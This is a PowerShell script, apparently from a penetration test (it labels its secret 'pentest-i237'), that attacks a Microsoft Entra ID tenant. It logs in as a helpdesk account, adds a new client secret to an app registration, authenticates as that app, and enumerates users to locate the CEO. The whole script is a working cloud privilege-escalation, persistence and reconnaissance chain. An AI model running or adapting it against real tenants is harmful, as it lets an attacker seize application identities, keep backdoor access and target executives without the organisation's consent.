$ErrorActionPreference='Continue'
$T='074e3f93-4944-43f3-9f8d-6847e6bd7e04'
$G='https://graph.microsoft.com/v1.0'
$b=@{grant_type='password';client_id='04b07795-8ddb-461a-bbee-02f9e1bf7b46';username='helpdesk.temp@mizanchain.com';password='<helpdesk.temp password>';scope='https://graph.microsoft.com/.default'}
$hr=Invoke-RestMethod -Method Post -Uri "https://login.microsoftonline.com/$T/oauth2/v2.0/token" -Body $b
$ht=$hr.access_token
$h=@{Authorization='Bearer '+$ht}
'== HELPDESK MEMBEROF'
$m=Invoke-RestMethod -Uri "$G/me/memberOf?`$select=displayName,roleTemplateId" -Headers $h
$m.value | ForEach-Object { "$($_.displayName) $($_.roleTemplateId)" }
'== ADD SECRET TO SIM-VENDOR'
$body=@{passwordCredential=@{displayName='pentest-i237'}} | ConvertTo-Json -Depth 4
try{ $s=Invoke-RestMethod -Method Post -Uri "$G/applications/5e40f32a-d206-4c88-a4de-12b4536a1056/addPassword" -Headers $h -Body $body -ContentType 'application/json'; 'KEYSET keyId='+$s.keyId+' end='+$s.endDateTime; $sec=$s.secretText; 'SECRETSET len='+$sec.Length }catch{ 'ADDERR'; $_.ErrorDetails.Message }
if(-not $sec){ exit }
'== APP TOKEN'
$b2=@{grant_type='client_credentials';client_id='a79f1031-ecdd-40a2-a2b6-ee49af3f20bd';client_secret=$sec;scope='https://graph.microsoft.com/.default'}
$a=Invoke-RestMethod -Method Post -Uri "https://login.microsoftonline.com/$T/oauth2/v2.0/token" -Body $b2
$at=$a.access_token; "APPTOK len=$($at.Length)"
$ah=@{Authorization='Bearer '+$at}
'== CEO'
$u=(Invoke-RestMethod -Uri "$G/users?`$select=displayName,userPrincipalName,jobTitle&`$filter=jobTitle eq 'Chief Executive Officer'" -Headers $ah)
if(-not $u.value){ $u=(Invoke-RestMethod -Uri "$G/users?`$select=displayName,userPrincipalName,jobTitle&`$top=25" -Headers $ah) }
$u.value | ForEach-Object { "$($_.displayName) | $($_.userPrincipalName) | $($_.jobTitle)" }
